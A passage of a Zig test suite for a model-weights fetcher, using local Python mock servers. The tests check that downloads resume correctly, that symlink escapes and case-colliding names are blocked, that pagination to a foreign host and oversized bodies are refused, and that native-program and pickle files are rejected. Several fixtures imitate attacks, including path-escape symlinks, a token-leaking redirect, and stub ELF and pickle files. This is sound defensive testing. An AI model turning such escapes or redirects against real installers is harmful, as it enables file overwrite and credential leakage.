    const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{root_abs});
    defer a.free(port_file);
    const srv_py = try std.fmt.allocPrint(a, "{s}/item2_srv.py", .{root_abs});
    defer a.free(srv_py);

    const py =
        \\import http.server, json, os, sys
        \\DATA = open(sys.argv[2], "rb").read()
        \\COMMIT = "1111111111111111111111111111111111111111"
        \\STATE = {"mode": "drop16k", "log": []}
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, *args): pass
        \\    def do_GET(self):
        \\        if self.path.startswith("/__mode__/"):
        \\            STATE["mode"] = self.path.split("/__mode__/", 1)[1]
        \\            self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"ok")
        \\            return
        \\        if self.path == "/__clear__":
        \\            STATE["log"] = []
        \\            self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"ok")
        \\            return
        \\        if self.path == "/__log__":
        \\            body = json.dumps(STATE["log"]).encode()
        \\            self.send_response(200); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        \\            return
        \\        if self.path.startswith(f"/api/models/org/item2/tree/{COMMIT}"):
        \\            body = json.dumps([{"type": "file", "path": "model.bin", "size": len(DATA)}]).encode()
        \\            self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        \\            return
        \\        if self.path == f"/org/item2/resolve/{COMMIT}/model.bin":
        \\            rng = self.headers.get("Range")
        \\            mode = STATE["mode"]
        \\            STATE["log"].append({"range": rng, "mode": mode})
        \\            if mode == "drop16k":
        \\                self.send_response(200); self.send_header("Content-Length", str(len(DATA))); self.end_headers()
        \\                self.wfile.write(DATA[:16384]); self.wfile.flush()
        \\                self.close_connection = True
        \\                return
        \\            if mode == "fail503":
        \\                self.send_response(503); self.send_header("Content-Length", "0"); self.end_headers()
        \\                return
        \\            if mode == "fail416_once" and rng:
        \\                STATE["mode"] = "ok"
        \\                self.send_response(416); self.send_header("Content-Length", "0"); self.end_headers()
        \\                return
        \\            if rng and rng.startswith("bytes="):
        \\                off = int(rng.split("=", 1)[1].split("-", 1)[0])
        \\                chunk = DATA[off:]
        \\                self.send_response(206)
        \\                self.send_header("Content-Range", f"bytes {off}-{len(DATA)-1}/{len(DATA)}")
        \\                self.send_header("Content-Length", str(len(chunk)))
        \\                self.end_headers()
        \\                self.wfile.write(chunk)
        \\                return
        \\            self.send_response(200); self.send_header("Content-Length", str(len(DATA))); self.end_headers(); self.wfile.write(DATA)
        \\            return
        \\        self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
        \\s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(s.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\s.serve_forever()
    ;
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = srv_py, .data = py });

    var srv = try std.process.spawn(io, .{
        .argv = &.{ "python3", srv_py, port_file, payload_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer srv.kill(io);

    const port = try test_port.waitForPortFile(a, io, port_file);
    const base_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{port});
    defer a.free(base_url);

    const yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: item2-test
        \\  version: 0.1.0
        \\weights:
        \\  m:
        \\    source: hf://org/item2@{s}
        \\    files:
        \\      model.bin: {s}
        \\
    , .{ commit_main, payload_sha });
    defer a.free(yaml);
    var m = try manifest.Manifest.parseFromYaml(a, yaml);
    defer m.deinit();
    const dep = &m.deps.items[0];
    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };

    // Part A: 16 KiB partial downloaded -> resume hits HTTP 503 -> MUST preserve .part (no byte-0 retry!)
    //         and next run with mode=ok MUST resume from bytes=16384-.
    const store_a = try std.fmt.allocPrint(a, "{s}/store_a", .{root_abs});
    defer a.free(store_a);
    try std.testing.expectError(
        fetcher.FetchError.Exited,
        fetcher.installDepWithOptions(a, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_a,
            .hf_api_base = base_url,
        }),
    );

    const u_503 = try std.fmt.allocPrint(a, "{s}/__mode__/fail503", .{base_url});
    defer a.free(u_503);
    var r1 = try tools.run(a, io, .hf_api, .{ .url = u_503, .env_lookup = .{} });
    r1.deinit(a);
    const u_clr = try std.fmt.allocPrint(a, "{s}/__clear__", .{base_url});
    defer a.free(u_clr);
    var r2 = try tools.run(a, io, .hf_api, .{ .url = u_clr, .env_lookup = .{} });
    r2.deinit(a);

    try std.testing.expectError(
        fetcher.FetchError.Exited,
        fetcher.installDepWithOptions(a, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_a,
            .hf_api_base = base_url,
        }),
    );

    const u_log = try std.fmt.allocPrint(a, "{s}/__log__", .{base_url});
    defer a.free(u_log);
    var rlog1 = try tools.run(a, io, .hf_api, .{ .url = u_log, .env_lookup = .{} });
    defer rlog1.deinit(a);
    // Must NOT have unlinked .part and fallen back to an un-ranged byte-0 request!
    try std.testing.expect(std.mem.indexOf(u8, rlog1.stdout, "\"range\": \"bytes=16384-\"") != null);
    try std.testing.expect(std.mem.indexOf(u8, rlog1.stdout, "\"range\": null") == null);

    // Now switch server to ok -> must resume from byte 16384 (proving .part survived the 503!).
    const u_ok = try std.fmt.allocPrint(a, "{s}/__mode__/ok", .{base_url});
    defer a.free(u_ok);
    var r3 = try tools.run(a, io, .hf_api, .{ .url = u_ok, .env_lookup = .{} });
    r3.deinit(a);
    var r4 = try tools.run(a, io, .hf_api, .{ .url = u_clr, .env_lookup = .{} });
    r4.deinit(a);

    var le_a = try fetcher.installDepWithOptions(a, io, dep, "metal", .{
        .target_triple = triple,
        .store_root = store_a,
        .hf_api_base = base_url,
    });
    defer le_a.deinit(a);

    var rlog2 = try tools.run(a, io, .hf_api, .{ .url = u_log, .env_lookup = .{} });
    defer rlog2.deinit(a);
    try std.testing.expect(std.mem.indexOf(u8, rlog2.stdout, "\"range\": \"bytes=16384-\"") != null);
    try std.testing.expect(std.mem.indexOf(u8, rlog2.stdout, "\"range\": null") == null);

    // Part B: HTTP 416 Range Not Satisfiable MUST still unlink .part and retry cleanly from byte 0.
    const store_b = try std.fmt.allocPrint(a, "{s}/store_b", .{root_abs});
    defer a.free(store_b);
    const u_drop = try std.fmt.allocPrint(a, "{s}/__mode__/drop16k", .{base_url});
    defer a.free(u_drop);
    var r5 = try tools.run(a, io, .hf_api, .{ .url = u_drop, .env_lookup = .{} });
    r5.deinit(a);
    try std.testing.expectError(
        fetcher.FetchError.Exited,
        fetcher.installDepWithOptions(a, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_b,
            .hf_api_base = base_url,
        }),
    );
    const u_416 = try std.fmt.allocPrint(a, "{s}/__mode__/fail416_once", .{base_url});
    defer a.free(u_416);
    var r6 = try tools.run(a, io, .hf_api, .{ .url = u_416, .env_lookup = .{} });
    r6.deinit(a);
    var r7 = try tools.run(a, io, .hf_api, .{ .url = u_clr, .env_lookup = .{} });
    r7.deinit(a);

    var le_b = try fetcher.installDepWithOptions(a, io, dep, "metal", .{
        .target_triple = triple,
        .store_root = store_b,
        .hf_api_base = base_url,
    });
    defer le_b.deinit(a);

    var rlog3 = try tools.run(a, io, .hf_api, .{ .url = u_log, .env_lookup = .{} });
    defer rlog3.deinit(a);
    try std.testing.expect(std.mem.indexOf(u8, rlog3.stdout, "\"mode\": \"fail416_once\"") != null);
    try std.testing.expect(std.mem.indexOf(u8, rlog3.stdout, "\"range\": null") != null);
}

test "#1523 item 3: symlinked .partial or hf-* dir fails closed without writing outside" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    const outside_dir = try std.fmt.allocPrint(a, "{s}/outside", .{root_abs});
    defer a.free(outside_dir);
    try std.Io.Dir.cwd().createDirPath(io, outside_dir);

    const store_a = try std.fmt.allocPrint(a, "{s}/store_a", .{root_abs});
    defer a.free(store_a);
    try std.Io.Dir.cwd().createDirPath(io, store_a);
    const partial_sym = try std.fmt.allocPrint(a, "{s}/.partial", .{store_a});
    defer a.free(partial_sym);
    try std.Io.Dir.cwd().symLink(io, outside_dir, partial_sym, .{ .is_directory = true });

    const commit_main = "2222222222222222222222222222222222222222";
    const yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: item3-test
        \\  version: 0.1.0
        \\weights:
        \\  m:
        \\    source: hf://org/item3@{s}
        \\    files:
        \\      config.json: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
    , .{commit_main});
    defer a.free(yaml);
    var m = try manifest.Manifest.parseFromYaml(a, yaml);
    defer m.deinit();
    const dep = &m.deps.items[0];
    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };

    // Case A: `.partial` itself is a symlink to `outside/` -> must fail closed with PathEscape before network/writes.
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.installDepWithOptions(a, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_a,
            .hf_api_base = "http://127.0.0.1:1",
        }),
    );

    // Outside directory must remain completely empty!
    var odir = try std.Io.Dir.cwd().openDir(io, outside_dir, .{ .iterate = true });
    defer odir.close(io);
    var oit = odir.iterate();
    try std.testing.expect((try oit.next(io)) == null);

    // Case B: `.partial` is a real directory, but `.partial/hf-<repo_tag>-<key>` is a symlink -> PathEscape.
    const store_b = try std.fmt.allocPrint(a, "{s}/store_b", .{root_abs});
    defer a.free(store_b);
    const partial_b = try std.fmt.allocPrint(a, "{s}/.partial", .{store_b});
    defer a.free(partial_b);
    try std.Io.Dir.cwd().createDirPath(io, partial_b);
    const rtag = fetcher.computeHfRepoTag("org/item3", null);
    const pkey = try fetcher.computeHfPartialKey(a, "org/item3", commit_main, null, dep.files.items, dep.pinned_files.items);
    const hf_sym = try std.fmt.allocPrint(a, "{s}/hf-{s}-{s}", .{ partial_b, rtag, pkey });
    defer a.free(hf_sym);
    try std.Io.Dir.cwd().symLink(io, outside_dir, hf_sym, .{ .is_directory = true });

    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.installDepWithOptions(a, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_b,
            .hf_api_base = "http://127.0.0.1:1",
        }),
    );
}

test "#1523 item 7: pinned foo.part + foo coexist without collision and case-aliases are rejected" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    // Part A: case-alias collisions in manifest `files:` must be rejected at parse time (APFS safety).
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: case-dup-1
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/m@3333333333333333333333333333333333333333
        \\    files:
        \\      Config.json: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\      config.json: bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
        \\
    ));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: case-dup-2
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/m@3333333333333333333333333333333333333333
        \\    files:
        \\      Dir: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\      dir/a.json: bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
        \\
    ));

    // Part B: pinned `foo.part` and `foo` in the same HF pack must BOTH install cleanly with exact bytes!
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    const commit_main = "3333333333333333333333333333333333333333";
    const foo_bytes = "real-foo-contents";
    const part_bytes = "real-foo-dot-part-contents";
    var foo_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(foo_bytes, &foo_raw, .{});
    const foo_sha = std.fmt.bytesToHex(foo_raw, .lower);
    var part_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(part_bytes, &part_raw, .{});
    const part_sha = std.fmt.bytesToHex(part_raw, .lower);

    const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{root_abs});
    defer a.free(port_file);
    const srv_py = try std.fmt.allocPrint(a, "{s}/item7_srv.py", .{root_abs});
    defer a.free(srv_py);
    const py =
        \\import http.server, json, os, sys
        \\COMMIT = "3333333333333333333333333333333333333333"
        \\FILES = {"foo": b"real-foo-contents", "foo.part": b"real-foo-dot-part-contents"}
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, *args): pass
        \\    def do_GET(self):
        \\        if self.path.startswith(f"/api/models/org/item7/tree/{COMMIT}"):
        \\            body = json.dumps([{"type": "file", "path": k, "size": len(v)} for k, v in FILES.items()]).encode()
        \\            self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        \\            return
        \\        prefix = f"/org/item7/resolve/{COMMIT}/"
        \\        if self.path.startswith(prefix):
        \\            name = self.path[len(prefix):]
        \\            if name in FILES:
        \\                b = FILES[name]
        \\                self.send_response(200); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
        \\                return
        \\        self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
        \\s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(s.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\s.serve_forever()
    ;
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = srv_py, .data = py });

    var srv = try std.process.spawn(io, .{
        .argv = &.{ "python3", srv_py, port_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer srv.kill(io);

    const port = try test_port.waitForPortFile(a, io, port_file);
    const base_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{port});
    defer a.free(base_url);

    // Order `foo.part` BEFORE `foo` so downloading `foo` would clobber `foo.part` if `.part` shared its namespace!
    const yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: item7-test
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/item7@{s}
        \\    files:
        \\      foo.part: {s}
        \\      foo: {s}
        \\
    , .{ commit_main, part_sha, foo_sha });
    defer a.free(yaml);
    var m = try manifest.Manifest.parseFromYaml(a, yaml);
    defer m.deinit();
    const store_root = try std.fmt.allocPrint(a, "{s}/store", .{root_abs});
    defer a.free(store_root);

    var le = try fetcher.installDepWithOptions(a, io, &m.deps.items[0], "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
        .hf_api_base = base_url,
    });
    defer le.deinit(a);

    const p_foo = try std.fmt.allocPrint(a, "{s}/weights/w/foo", .{store_root});
    defer a.free(p_foo);
    const got_foo = try std.Io.Dir.cwd().readFileAlloc(io, p_foo, a, .limited(1024));
    defer a.free(got_foo);
    const p_part = try std.fmt.allocPrint(a, "{s}/weights/w/foo.part", .{store_root});
    defer a.free(p_part);
    const got_part = try std.Io.Dir.cwd().readFileAlloc(io, p_part, a, .limited(1024));
    defer a.free(got_part);
    try std.testing.expectEqualStrings(foo_bytes, got_foo);
    try std.testing.expectEqualStrings(part_bytes, got_part);
}

test "hf files: every page is read, names with URL characters work, and a refused package costs no second download" {
    // A stand-in for the Hugging Face API that returns its file list in pages of two entries.
    const HfPages = struct {
        root: []const u8,
        base: []const u8,
        srv: std.process.Child,

        const REV = "3333333333333333333333333333333333333333";
        const py =
            \\import hashlib, http.server, json, os, sys
            \\from urllib.parse import parse_qs, unquote, urlsplit
            \\REV = "3333333333333333333333333333333333333333"
            \\ODD = ["a#b.json", "a?b.json", "a b.json", "a%41.json", "a+b.json", "\u00fc.json"]
            \\REPOS = {
            \\    "paged": {n: n.encode() * 3 for n in ["a.json", "b.json", "c.json", "sub/d.json", "z.bin"]},
            \\    "foreign": {"a.json": b"a", "b.json": b"b"},
            \\    "endless": {"a.json": b"a"},
            \\    "joined": {"Data.json": b"1", "data.json": b"2", "Sub/a.json": b"3", "sub/b.json": b"4"},
            \\    "program": {"a.safetensors": b"{}", "z.bin": b"\x7fELF" + bytes(60)},
            \\    "spoofed": {"a.safetensors": b"no header", "z.bin": b"data"},
            \\    "pickled": {"a.json": b"{}", "z.pt": b"pickle"},
            \\    # "a" and "aA.json" are what an unescaped name asks for.
            \\    "odd": {**{n: b"right bytes of " + n.encode() for n in ODD}, "a": b"WRONG", "aA.json": b"WRONG"},
            \\}
            \\class H(http.server.BaseHTTPRequestHandler):
            \\    def log_message(self, *args): pass
            \\    def answer(self, code, body, link=None):
            \\        self.send_response(code)
            \\        if link: self.send_header("Link", f'<{link}>; rel="next"')
            \\        self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
            \\    def do_GET(self):
            \\        u = urlsplit(self.path)
            \\        me = f"http://127.0.0.1:{self.server.server_address[1]}"
            \\        parts = u.path.split("/")
            \\        if u.path.startswith("/api/models/org/"):
            \\            repo = parts[4]
            \\            start = int(parse_qs(u.query).get("cursor", ["0"])[0])
            \\            names = sorted(REPOS[repo])
            \\            size = len(names) if repo == "odd" else 2
            \\            items = [{"type": "file", "path": n, "size": len(REPOS[repo][n])} for n in names[start:start + size]]
            \\            link = None
            \\            if start + size < len(names): link = f"{me}{u.path}?recursive=true&cursor={start + size}"
            \\            if repo == "foreign": link = f"http://127.0.0.1:1{u.path}?cursor=2"
            \\            if repo == "endless": link = f"{me}{u.path}?recursive=true&cursor=0"
            \\            return self.answer(200, json.dumps(items).encode(), link)
            \\        with open(sys.argv[1] + ".log", "a") as log: log.write(u.path + "\n")
            \\        body = REPOS[parts[2]].get(unquote(u.path.split(f"/resolve/{REV}/", 1)[-1]))
            \\        self.answer(404, b"") if body is None else self.answer(200, body)
            \\s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
            \\with open(sys.argv[1] + ".tmp", "w") as f:
            \\    f.write(str(s.server_address[1]) + "\n")
            \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
            \\s.serve_forever()
        ;

        fn start(a: std.mem.Allocator, io: std.Io, root: []const u8) !@This() {
            const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{root});
            const script = try std.fmt.allocPrint(a, "{s}/hf_pages.py", .{root});
            try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = script, .data = py });
            var srv = try std.process.spawn(io, .{
                .argv = &.{ "python3", script, port_file },
                .stdout = .ignore,
                .stderr = .ignore,
            });
            errdefer srv.kill(io);
            const port = try test_port.waitForPortFile(a, io, port_file);
            return .{ .root = root, .base = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{port}), .srv = srv };
        }

        /// Installs `org/<repo>` with the lines of `files` as its `files:` section. Returns the folder.
        fn install(self: *const @This(), a: std.mem.Allocator, io: std.Io, repo: []const u8, tag: []const u8, files: []const u8) ![]const u8 {
            const yaml = try std.fmt.allocPrint(a,
                \\package:
                \\  name: hf-pages
                \\  version: 0.1.0
                \\weights:
                \\  w:
                \\    source: hf://org/{s}@{s}
                \\    files:
                \\{s}
            , .{ repo, REV, files });
            var m = try manifest.Manifest.parseFromYaml(a, yaml);
            const store_root = try std.fmt.allocPrint(a, "{s}/store-{s}-{s}", .{ self.root, repo, tag });
            _ = try fetcher.installDepWithOptions(a, io, &m.deps.items[0], "metal", .{
                .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .store_root = store_root,
                .hf_api_base = self.base,
            });
            return std.fmt.allocPrint(a, "{s}/weights/w", .{store_root});
        }

        fn expectFile(a: std.mem.Allocator, io: std.Io, dir: []const u8, name: []const u8, want: []const u8) !void {
            const path = try std.fmt.allocPrint(a, "{s}/{s}", .{ dir, name });
            const got = std.Io.Dir.cwd().readFileAlloc(io, path, a, .limited(1024)) catch |err| {
                std.debug.print("{s}: {s}\n", .{ name, @errorName(err) });
                return err;
            };
            errdefer std.debug.print("{s}\n", .{name});
            try std.testing.expectEqualStrings(want, got);
        }

        fn pinLine(a: std.mem.Allocator, name: []const u8, body: []const u8) ![]const u8 {
            var digest: [32]u8 = undefined;
            std.crypto.hash.sha2.Sha256.hash(body, &digest, .{});
            return std.fmt.allocPrint(a, "      \"{s}\": {s}\n", .{ name, &std.fmt.bytesToHex(digest, .lower) });
        }
    };

    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    var hf = try HfPages.start(a, io, try tmp.dir.realPathFileAlloc(io, ".", a));
    defer hf.srv.kill(io);

    const names = [_][]const u8{ "a.json", "b.json", "c.json", "sub/d.json" };
    const listed = try hf.install(a, io, "paged", "list", "      - \"*.json\"\n      - \"sub/*.json\"\n");
    for (names) |n| try HfPages.expectFile(a, io, listed, n, try std.mem.concat(a, u8, &.{ n, n, n }));

    const last = "sub/d.jsonsub/d.jsonsub/d.json";
    const pinned = try hf.install(a, io, "paged", "pin", try HfPages.pinLine(a, "sub/d.json", last));
    try HfPages.expectFile(a, io, pinned, "sub/d.json", last);

    // The next page is on another server, which must not get the request (it could hold a token).
    try std.testing.expectError(fetcher.FetchError.InsecureUrl, hf.install(a, io, "foreign", "list", "      - \"*.json\"\n"));
    // The list never ends.
    try std.testing.expectError(fetcher.FetchError.CommandFailed, hf.install(a, io, "endless", "list", "      - \"*.json\"\n"));

    // Two names that are one on many disks (#2033).
    try std.testing.expectError(fetcher.FetchError.PathEscape, hf.install(a, io, "joined", "list", "      - Data.json\n      - data.json\n"));
    const joined_pins = try std.mem.concat(a, u8, &.{ try HfPages.pinLine(a, "Sub/a.json", "3"), try HfPages.pinLine(a, "sub/b.json", "4") });
    try std.testing.expectError(fetcher.FetchError.PathEscape, hf.install(a, io, "joined", "pin", joined_pins));

    const odd_names = [_][]const u8{ "a#b.json", "a?b.json", "a b.json", "a%41.json", "a+b.json", "\u{fc}.json" };
    var failed: usize = 0;
    for (odd_names, 0..) |n, i| {
        const want = try std.mem.concat(a, u8, &.{ "right bytes of ", n });
        for ([_]struct { []const u8, []const u8 }{
            .{ "list", try std.fmt.allocPrint(a, "      - \"{s}\"\n", .{n}) },
            .{ "pin", try HfPages.pinLine(a, n, want) },
        }) |form| {
            // A pinned name must not have the characters of a pattern.
            if (n[1] == '?' and form[0][0] == 'p') continue;
            const tag = try std.fmt.allocPrint(a, "{s}{d}", .{ form[0], i });
            const result: anyerror!void = if (hf.install(a, io, "odd", tag, form[1])) |dir|
                HfPages.expectFile(a, io, dir, n, want)
            else |err|
                err;
            result catch |err| {
                std.debug.print("HFNAME '{s}' ({s}): {s}\n", .{ n, form[0], @errorName(err) });
                failed += 1;
            };
        }
    }
    try std.testing.expectEqual(@as(usize, 0), failed);

    // Each refused package is installed twice (#2377). A native program stops the install before the
    // weights, a pickle file before every download, and nothing is loaded a second time.
    const elf = "\x7fELF" ++ @as([60]u8, @splat(0));
    const Refused = struct { repo: []const u8, weights: ?[]const u8, other: []const u8, other_body: []const u8, weight_requests: usize, other_requests: usize };
    for ([_]Refused{
        .{ .repo = "program", .weights = "{}", .other = "z.bin", .other_body = elf, .weight_requests = 0, .other_requests = 1 },
        .{ .repo = "spoofed", .weights = "no header", .other = "z.bin", .other_body = "data", .weight_requests = 1, .other_requests = 1 },
        .{ .repo = "pickled", .weights = null, .other = "z.pt", .other_body = "pickle", .weight_requests = 0, .other_requests = 0 },
    }) |r| {
        const weight_pin = if (r.weights) |body| try HfPages.pinLine(a, "a.safetensors", body) else "";
        const pins = try std.mem.concat(a, u8, &.{ weight_pin, try HfPages.pinLine(a, r.other, r.other_body) });
        for (0..2) |_| {
            try std.testing.expectError(fetcher.FetchError.SecurityScanFailed, hf.install(a, io, r.repo, "pin", pins));
        }
        const log = try std.Io.Dir.cwd().readFileAlloc(io, try std.fmt.allocPrint(a, "{s}/port.txt.log", .{hf.root}), a, .limited(64 * 1024));
        errdefer std.debug.print("{s}:\n{s}\n", .{ r.repo, log });
        const base = try std.fmt.allocPrint(a, "/org/{s}/resolve/{s}/", .{ r.repo, HfPages.REV });
        try std.testing.expectEqual(r.weight_requests, std.mem.count(u8, log, try std.mem.concat(a, u8, &.{ base, "a.safetensors" })));
        try std.testing.expectEqual(r.other_requests, std.mem.count(u8, log, try std.mem.concat(a, u8, &.{ base, r.other })));
    }
}

test "#1523 item 8: exact HF max_filesize cap post-download rejects +1 byte overshoot and chunked overshoot" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    const commit_main = "4444444444444444444444444444444444444444";
    const commit_extra = "5555555555555555555555555555555555555555";
    const chunked_body = "0123456789abcdef0123456789abcdef"; // 32 bytes > tree size 16
    var chunked_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(chunked_body, &chunked_raw, .{});
    const chunked_sha = std.fmt.bytesToHex(chunked_raw, .lower);

    // SHA-256 of (64 MiB + 1) zero bytes:
    var h64 = std.crypto.hash.sha2.Sha256.init(.{});
    const zero_block: [4096]u8 = @splat(0);
    var rem: usize = fetcher.HF_EXTRA_FILE_MAX_BYTES + 1;
    while (rem >= zero_block.len) : (rem -= zero_block.len) {
        h64.update(&zero_block);
    }
    if (rem > 0) h64.update(zero_block[0..rem]);
    var extra_raw: [32]u8 = undefined;
    h64.final(&extra_raw);
    const extra_sha = std.fmt.bytesToHex(extra_raw, .lower);

    const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{root_abs});
    defer a.free(port_file);
    const srv_py = try std.fmt.allocPrint(a, "{s}/item8_srv.py", .{root_abs});
    defer a.free(srv_py);
    const py =
        \\import http.server, json, os, sys
        \\C_MAIN = "4444444444444444444444444444444444444444"
        \\C_EXTRA = "5555555555555555555555555555555555555555"
        \\EXTRA_LEN = 64 * 1024 * 1024 + 1
        \\CHUNKED = b"0123456789abcdef0123456789abcdef"
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    protocol_version = "HTTP/1.1"
        \\    def log_message(self, *args): pass
        \\    def do_GET(self):
        \\        if self.path.startswith(f"/api/models/org/item8/tree/{C_MAIN}"):
        \\            body = json.dumps([{"type": "file", "path": "chunked.bin", "size": 16}]).encode()
        \\            self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        \\            return
        \\        if self.path == f"/org/item8/resolve/{C_MAIN}/chunked.bin":
        \\            self.send_response(200)
        \\            self.send_header("Transfer-Encoding", "chunked")
        \\            self.end_headers()
        \\            self.wfile.write(f"{len(CHUNKED):x}\r\n".encode() + CHUNKED + b"\r\n0\r\n\r\n")
        \\            return
        \\        if self.path == f"/org/extra/resolve/{C_EXTRA}/big.json":
        \\            self.send_response(200)
        \\            self.send_header("Content-Length", str(EXTRA_LEN))
        \\            self.end_headers()
        \\            blk = b"\x00" * (1024 * 1024)
        \\            rem = EXTRA_LEN
        \\            while rem >= len(blk):
        \\                self.wfile.write(blk)
        \\                rem -= len(blk)
        \\            if rem:
        \\                self.wfile.write(b"\x00" * rem)
        \\            return
        \\        self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
        \\s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(s.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\s.serve_forever()
    ;
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = srv_py, .data = py });

    var srv = try std.process.spawn(io, .{
        .argv = &.{ "python3", srv_py, port_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer srv.kill(io);

    const port = try test_port.waitForPortFile(a, io, port_file);
    const base_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{port});
    defer a.free(base_url);
    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };

    // Case A: chunked response (no Content-Length) sends 32 bytes > tree size 16 -> OutputTooLarge.
    {
        const yaml_a = try std.fmt.allocPrint(a,
            \\package:
            \\  name: item8-chunked
            \\  version: 0.1.0
            \\weights:
            \\  w:
            \\    source: hf://org/item8@{s}
            \\    files:
            \\      chunked.bin: {s}
            \\
        , .{ commit_main, chunked_sha });
        defer a.free(yaml_a);
        var m_a = try manifest.Manifest.parseFromYaml(a, yaml_a);
        defer m_a.deinit();
        const store_a = try std.fmt.allocPrint(a, "{s}/store_a", .{root_abs});
        defer a.free(store_a);
        try std.testing.expectError(
            fetcher.FetchError.OutputTooLarge,
            fetcher.installDepWithOptions(a, io, &m_a.deps.items[0], "metal", .{
                .target_triple = triple,
                .store_root = store_a,
                .hf_api_base = base_url,
            }),
        );
    }

    // Case B: extra-repo file sends exact 64 MiB + 1 byte (within curl's +64 KiB redirect headroom) -> OutputTooLarge.
    {
        const yaml_b = try std.fmt.allocPrint(a,
            \\package:
            \\  name: item8-extra64
            \\  version: 0.1.0
